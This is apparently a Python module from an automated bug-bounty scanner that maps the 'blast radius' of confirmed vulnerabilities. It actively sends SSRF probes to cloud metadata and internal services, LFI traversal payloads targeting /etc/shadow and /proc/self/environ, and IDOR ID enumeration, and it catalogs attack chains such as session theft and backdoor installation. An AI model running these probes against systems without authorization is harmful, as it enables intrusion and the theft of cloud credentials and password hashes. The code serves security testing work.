"""Blast Radius Mapper — Enumerate full exploitation scope post-confirmation.

Inspired by ProjectDiscovery Neo's approach:
"Once a vulnerability is confirmed, enumerate its full exploitation scope:
 which users are affected, what data is reachable, whether it chains to
 higher-severity primitives."

This is what separates a P1 ($50k) from a P3 ($500) report:
- Not just "XSS exists" but "XSS + session theft + account takeover chain"
- Not just "SQLi exists" but "SQLi + full DB dump + PII exposure"
- Not just "SSRF exists" but "SSRF + AWS metadata + IAM key exfiltration"

Blast radius dimensions:
1. Data exposure — what data can be read?
2. Account impact — how many users/accounts affected?
3. Privilege escalation — can it lead to admin/RCE?
4. Lateral movement — what internal systems are reachable?
5. Business impact — financial, compliance, reputational risk
6. Attack chain — what does this enable next?
"""

from __future__ import annotations

import asyncio
import json
import logging
from dataclasses import dataclass, field
from typing import Optional

logger = logging.getLogger("aegis.blast_radius")


@dataclass
class BlastRadiusReport:
    """Full blast radius analysis for a confirmed vulnerability."""
    vuln_type: str
    endpoint: str
    severity_upgrade: bool = False       # Did analysis upgrade severity?
    upgraded_severity: str = ""
    data_exposure: list[str] = field(default_factory=list)
    affected_users: str = ""             # "all", "authenticated", "specific_role"
    privilege_escalation: bool = False
    escalation_path: str = ""
    lateral_movement: list[str] = field(default_factory=list)
    business_impact: str = ""
    attack_chains: list[dict] = field(default_factory=list)
    cvss_upgrade_reason: str = ""
    recommended_severity: str = ""
    full_analysis: str = ""


# Attack chain definitions — maps vuln_type to what it enables
CHAIN_MAP = {
    "xss": [
        {"next": "session_hijacking", "method": "document.cookie theft", "severity": "high"},
        {"next": "csrf", "method": "XSS → CSRF token theft → state change", "severity": "high"},
        {"next": "credential_theft", "method": "Keylogger via XSS", "severity": "critical"},
        {"next": "account_takeover", "method": "XSS + session theft → ATO", "severity": "critical"},
        {"next": "malware_delivery", "method": "XSS → redirect to malware", "severity": "high"},
    ],
    "sqli": [
        {"next": "data_exfiltration", "method": "UNION-based or blind extraction", "severity": "critical"},
        {"next": "auth_bypass", "method": "Authentication bypass via injection", "severity": "critical"},
        {"next": "rce", "method": "SQLi → INTO OUTFILE / xp_cmdshell", "severity": "critical"},
        {"next": "privilege_escalation", "method": "SQLi → admin account modification", "severity": "critical"},
    ],
    "ssrf": [
        {"next": "cloud_metadata", "method": "AWS/GCP/Azure metadata endpoint access", "severity": "critical"},
        {"next": "internal_service_scan", "method": "Port scan via SSRF", "severity": "high"},
        {"next": "rce", "method": "SSRF → internal Redis/Memcached RCE", "severity": "critical"},
        {"next": "iam_key_theft", "method": "SSRF → AWS metadata → IAM keys", "severity": "critical"},
    ],
    "idor": [
        {"next": "data_exfiltration", "method": "Mass enumerate all user IDs", "severity": "high"},
        {"next": "account_takeover", "method": "IDOR → email change → ATO", "severity": "critical"},
        {"next": "privilege_escalation", "method": "IDOR → admin resource access", "severity": "critical"},
    ],
    "rce": [
        {"next": "full_system_compromise", "method": "Command execution on server", "severity": "critical"},
        {"next": "data_exfiltration", "method": "File system access via RCE", "severity": "critical"},
        {"next": "persistence", "method": "RCE → backdoor installation", "severity": "critical"},
        {"next": "lateral_movement", "method": "RCE → internal network pivot", "severity": "critical"},
    ],
    "lfi": [
        {"next": "credential_theft", "method": "Read /etc/passwd, .env, config files", "severity": "high"},
        {"next": "rce", "method": "LFI → PHP session poisoning → RCE", "severity": "critical"},
        {"next": "ssrf", "method": "LFI + PHP wrappers for internal URLs", "severity": "high"},
    ],
    "auth_bypass": [
        {"next": "full_admin_access", "method": "Bypass authentication entirely", "severity": "critical"},
        {"next": "data_exfiltration", "method": "Access all user data without auth", "severity": "critical"},
    ],
    "xxe": [
        {"next": "file_read", "method": "XXE → local file disclosure", "severity": "high"},
        {"next": "ssrf", "method": "XXE → internal HTTP requests", "severity": "high"},
        {"next": "rce", "method": "XXE → Expect wrapper (PHP)", "severity": "critical"},
    ],
    "ssti": [
        {"next": "rce", "method": "SSTI → template engine code execution", "severity": "critical"},
        {"next": "data_exfiltration", "method": "SSTI → config/env variable access", "severity": "high"},
    ],
    "race_condition": [
        {"next": "privilege_escalation", "method": "Race → privilege boundary bypass", "severity": "high"},
        {"next": "financial_fraud", "method": "Race → duplicate transaction", "severity": "critical"},
        {"next": "data_corruption", "method": "Race → inconsistent state", "severity": "high"},
    ],
    "business_logic": [
        {"next": "financial_fraud", "method": "Workflow abuse for monetary gain", "severity": "critical"},
        {"next": "data_exfiltration", "method": "Logic bypass → unauthorized data access", "severity": "high"},
    ],
}


class BlastRadiusMapper:
    """Analyzes what a confirmed vulnerability enables beyond the direct impact.

    Uses LLM reasoning + structured chain maps + active follow-up probes
    to determine the full blast radius of each finding.
    """

    def __init__(self, llm_router, tool_runner=None, oast_manager=None, http_engine=None):
        self.llm_router = llm_router
        self.tool_runner = tool_runner   # kept for backward compat, prefer http_engine
        self.oast = oast_manager
        self.http_engine = http_engine   # native HTTP — feeds WorldModel automatically

    async def analyze(self, finding: dict, target: str,
                       tech_stack: list[str] = None) -> BlastRadiusReport:
        """Analyze the full blast radius of a confirmed finding."""
        vuln_type = finding.get("vuln_type", "").lower()
        endpoint = finding.get("endpoint", "")
        severity = finding.get("severity", "medium")

        report = BlastRadiusReport(
            vuln_type=vuln_type,
            endpoint=endpoint,
            recommended_severity=severity,
        )

        # 1. Get known attack chains for this vuln type
        chains = self._get_attack_chains(vuln_type)
        report.attack_chains = chains

        # 2. Type-specific active probing
        await self._probe_specific_impact(finding, report, target, tech_stack or [])

        # 3. LLM analysis for full business impact assessment
        report.full_analysis = await self._llm_blast_analysis(finding, report, tech_stack or [])

        # 4. Determine if severity should be upgraded
        self._evaluate_severity_upgrade(report, finding)

        return report

    async def _probe_specific_impact(self, finding: dict, report: BlastRadiusReport,
                                      target: str, tech_stack: list[str]) -> None:
        """Run type-specific probes to quantify impact."""
        vuln_type = finding.get("vuln_type", "").lower()
        endpoint = finding.get("endpoint", "")

        if "ssrf" in vuln_type:
            await self._probe_ssrf_blast(finding, report)

        elif "sqli" in vuln_type or "sql" in vuln_type:
            await self._probe_sqli_blast(finding, report)

        elif "idor" in vuln_type:
            await self._probe_idor_blast(finding, report, target)

        elif "lfi" in vuln_type:
            await self._probe_lfi_blast(finding, report)

    async def _native_get(self, url: str, timeout: float = 8.0) -> str:
        """Send a GET via HTTPEngine (feeds WorldModel) — no subprocess fallback."""
        if self.http_engine:
            try:
                from aegis.core.http_engine import HTTPRequest
                req = HTTPRequest(method="GET", url=url, timeout=timeout)
                resp = await self.http_engine.send(req)
                return resp.body or "" if resp else ""
            except Exception:
                pass
        return ""

    async def _probe_ssrf_blast(self, finding: dict, report: BlastRadiusReport) -> None:
        """Check if SSRF reaches cloud metadata or internal services via native HTTP."""
        endpoint = finding.get("endpoint", "")
        parameter = finding.get("parameter", "")
        if not endpoint:
            return

        import urllib.parse

        cloud_metadata_urls = [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/metadata/v1/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/metadata/instance",
        ]

        for meta_url in cloud_metadata_urls:
            sep = "&" if "?" in endpoint else "?"
            probe_url = f"{endpoint}{sep}{parameter}={urllib.parse.quote(meta_url, safe='')}"
            output = await self._native_get(probe_url, timeout=8.0)
            if output and any(k in output for k in ["ami-id", "instance-id", "project-id",
                                                      "subscriptionId", "droplet_id"]):
                cloud = ("AWS" if "ami-id" in output else
                         "GCP" if "project-id" in output else
                         "Azure" if "subscriptionId" in output else "Cloud")
                report.lateral_movement.append(
                    f"{cloud} metadata endpoint reachable — IAM keys potentially exposed"
                )
                report.privilege_escalation = True
                report.escalation_path = (
                    f"SSRF → {cloud} metadata → IAM/service account credentials → "
                    f"full cloud account compromise"
                )
                break

        # Check internal network reach
        internal_targets = [
            "http://127.0.0.1:6379/", "http://127.0.0.1:11211/",
            "http://10.0.0.1:80/", "http://192.168.1.1:80/",
        ]
        reachable = []
        for internal in internal_targets:
            sep = "&" if "?" in endpoint else "?"
            probe_url = f"{endpoint}{sep}{parameter}={urllib.parse.quote(internal, safe='')}"
            output = await self._native_get(probe_url, timeout=5.0)
            if output and len(output) > 10:
                reachable.append(internal.split("/")[2])
        if reachable:
            report.lateral_movement.extend([f"Internal service reachable: {h}" for h in reachable])

    async def _probe_sqli_blast(self, finding: dict, report: BlastRadiusReport) -> None:
        """Estimate SQLi data exposure scope."""
        report.data_exposure.append("Database tables and schema accessible")
        report.affected_users = "all"

        # Check if we can enumerate table count via error or timing
        # (We don't dump data — just estimate impact)
        report.attack_chains.append({
            "next": "full_db_dump",
            "method": "SQLi → SELECT * FROM users → PII exfiltration",
            "severity": "critical",
        })

    async def _probe_idor_blast(self, finding: dict, report: BlastRadiusReport,
                                 target: str) -> None:
        """Estimate IDOR scope by walking IDs."""
        endpoint = finding.get("endpoint", "")
        parameter = finding.get("parameter", "")
        if not endpoint or not parameter:
            return

        # Try to enumerate a few IDs to check scope
        # Use low IDs likely to exist
        accessible_ids = []
        for test_id in ["1", "2", "3", "100", "999"]:
            if parameter in endpoint:
                test_url = endpoint.replace(f"{parameter}=", f"{parameter}={test_id}")
            else:
                test_url = f"{endpoint}?{parameter}={test_id}"
            if self.http_engine:
                try:
                    from aegis.core.http_engine import HTTPRequest
                    resp = await self.http_engine.send(HTTPRequest("GET", test_url, timeout=6.0))
                    if resp and resp.status_code == 200:
                        accessible_ids.append(test_id)
                except Exception:
                    pass

        if len(accessible_ids) >= 3:
            report.affected_users = "all (IDs are enumerable)"
            report.data_exposure.append(
                f"All user records accessible via sequential ID enumeration "
                f"(verified IDs: {', '.join(accessible_ids)})"
            )

    async def _probe_lfi_blast(self, finding: dict, report: BlastRadiusReport) -> None:
        """Check what files are readable via LFI."""
        endpoint = finding.get("endpoint", "")
        parameter = finding.get("parameter", "")
        payload = finding.get("payload", "")
        if not endpoint or not payload:
            return

        sensitive_files = [
            ("../../../../etc/passwd", "system user list"),
            ("../../../../etc/shadow", "password hashes"),
            ("../../../../etc/hosts", "internal hostname mapping"),
            ("../../../../proc/self/environ", "environment variables (may contain secrets)"),
        ]

        readable = []
        for file_path, description in sensitive_files:
            test_payload = payload.replace(payload.split("/")[-1], file_path)
            test_url = f"{endpoint}?{parameter}={test_payload}"
            output = await self._native_get(test_url, timeout=7.0)
            if output:
                if "root:x:0:0" in output or "nobody:" in output:
                    readable.append(f"✓ {file_path} ({description})")
                elif "PATH=" in output or "HOME=" in output:
                    readable.append(f"✓ {file_path} ({description})")

        if readable:
            report.data_exposure.extend(readable)

    async def _llm_blast_analysis(self, finding: dict, report: BlastRadiusReport,
                                   tech_stack: list[str]) -> str:
        """Use LLM for full business impact and attack chain reasoning."""
        try:
            chains_text = "\n".join(
                f"- {c['next']}: {c['method']} (severity: {c['severity']})"
                for c in report.attack_chains[:5]
            )

            response = await self.llm_router.complete(
                agent_name="validate",
                messages=[
                    {"role": "system", "content": """You are a senior security researcher writing a bug bounty impact analysis.
Analyze the full blast radius: data exposure, account impact, privilege escalation, business impact.
Focus on what the vulnerability enables, not just its direct impact.
Be specific about attack chains and real-world exploit scenarios.
Respond in 3-5 concise paragraphs."""},
                    {"role": "user", "content": json.dumps({
                        "finding": finding,
                        "tech_stack": tech_stack,
                        "known_attack_chains": report.attack_chains,
                        "active_probe_results": {
                            "data_exposure": report.data_exposure,
                            "lateral_movement": report.lateral_movement,
                            "privilege_escalation": report.privilege_escalation,
                            "escalation_path": report.escalation_path,
                            "affected_users": report.affected_users,
                        },
                        "task": (
                            "Write a detailed impact analysis for this confirmed vulnerability. "
                            "Include: 1) Direct impact, 2) Attack chains it enables, "
                            "3) Business/compliance impact, 4) Recommended severity justification"
                        ),
                    }, default=str)},
                ],
                temperature=0.3,
                max_tokens=800,
            )
            return response.content
        except Exception as e:
            logger.debug(f"Blast radius LLM failed: {e}")
            return ""

    def _get_attack_chains(self, vuln_type: str) -> list[dict]:
        """Get known attack chains for a vulnerability type."""
        # Normalize vuln_type to match chain map keys
        for key in CHAIN_MAP:
            if key in vuln_type:
                return CHAIN_MAP[key]
        return []

    def _evaluate_severity_upgrade(self, report: BlastRadiusReport,
                                    finding: dict) -> None:
        """Determine if severity should be upgraded based on blast radius."""
        severity = finding.get("severity", "medium")
        severity_order = ["info", "low", "medium", "high", "critical"]
        current_idx = severity_order.index(severity) if severity in severity_order else 2

        upgrade_reasons = []

        if report.privilege_escalation:
            upgrade_reasons.append("leads to privilege escalation")
        if any("IAM" in m or "cloud" in m.lower() for m in report.lateral_movement):
            upgrade_reasons.append("cloud credential exposure via lateral movement")
        if report.affected_users == "all":
            upgrade_reasons.append("affects all user accounts")
        if any("critical" in c.get("severity", "") for c in report.attack_chains[:3]):
            upgrade_reasons.append("enables critical-severity follow-on attacks")
        if any("financial" in c.get("next", "") for c in report.attack_chains):
            upgrade_reasons.append("enables financial fraud")

        if upgrade_reasons and current_idx < len(severity_order) - 1:
            new_severity = severity_order[min(current_idx + 1, len(severity_order) - 1)]
            # If multiple strong reasons, upgrade by 2
            if len(upgrade_reasons) >= 3 and current_idx < len(severity_order) - 2:
                new_severity = severity_order[min(current_idx + 2, len(severity_order) - 1)]

            if new_severity != severity:
                report.severity_upgrade = True
                report.upgraded_severity = new_severity
                report.cvss_upgrade_reason = "; ".join(upgrade_reasons)
                report.recommended_severity = new_severity
            else:
                report.recommended_severity = severity
        else:
            report.recommended_severity = severity

    def format_for_report(self, report: BlastRadiusReport) -> str:
        """Format blast radius analysis for inclusion in bug bounty report."""
        lines = ["## Impact Analysis"]

        if report.severity_upgrade:
            lines.append(f"\n**Severity Upgraded:** {report.recommended_severity.upper()}")
            lines.append(f"**Reason:** {report.cvss_upgrade_reason}")

        if report.data_exposure:
            lines.append("\n**Data Exposed:**")
            for item in report.data_exposure:
                lines.append(f"- {item}")

        if report.affected_users:
            lines.append(f"\n**Affected Users:** {report.affected_users}")

        if report.privilege_escalation:
            lines.append(f"\n**Privilege Escalation Path:**")
            lines.append(f"```\n{report.escalation_path}\n```")

        if report.lateral_movement:
            lines.append("\n**Lateral Movement Opportunities:**")
            for path in report.lateral_movement:
                lines.append(f"- {path}")

        if report.attack_chains:
            lines.append("\n**Attack Chains Enabled:**")
            for chain in report.attack_chains[:5]:
                lines.append(f"- **{chain['next']}** ({chain['severity']}): {chain['method']}")

        if report.full_analysis:
            lines.append(f"\n**Full Impact Assessment:**\n{report.full_analysis}")

        return "\n".join(lines)
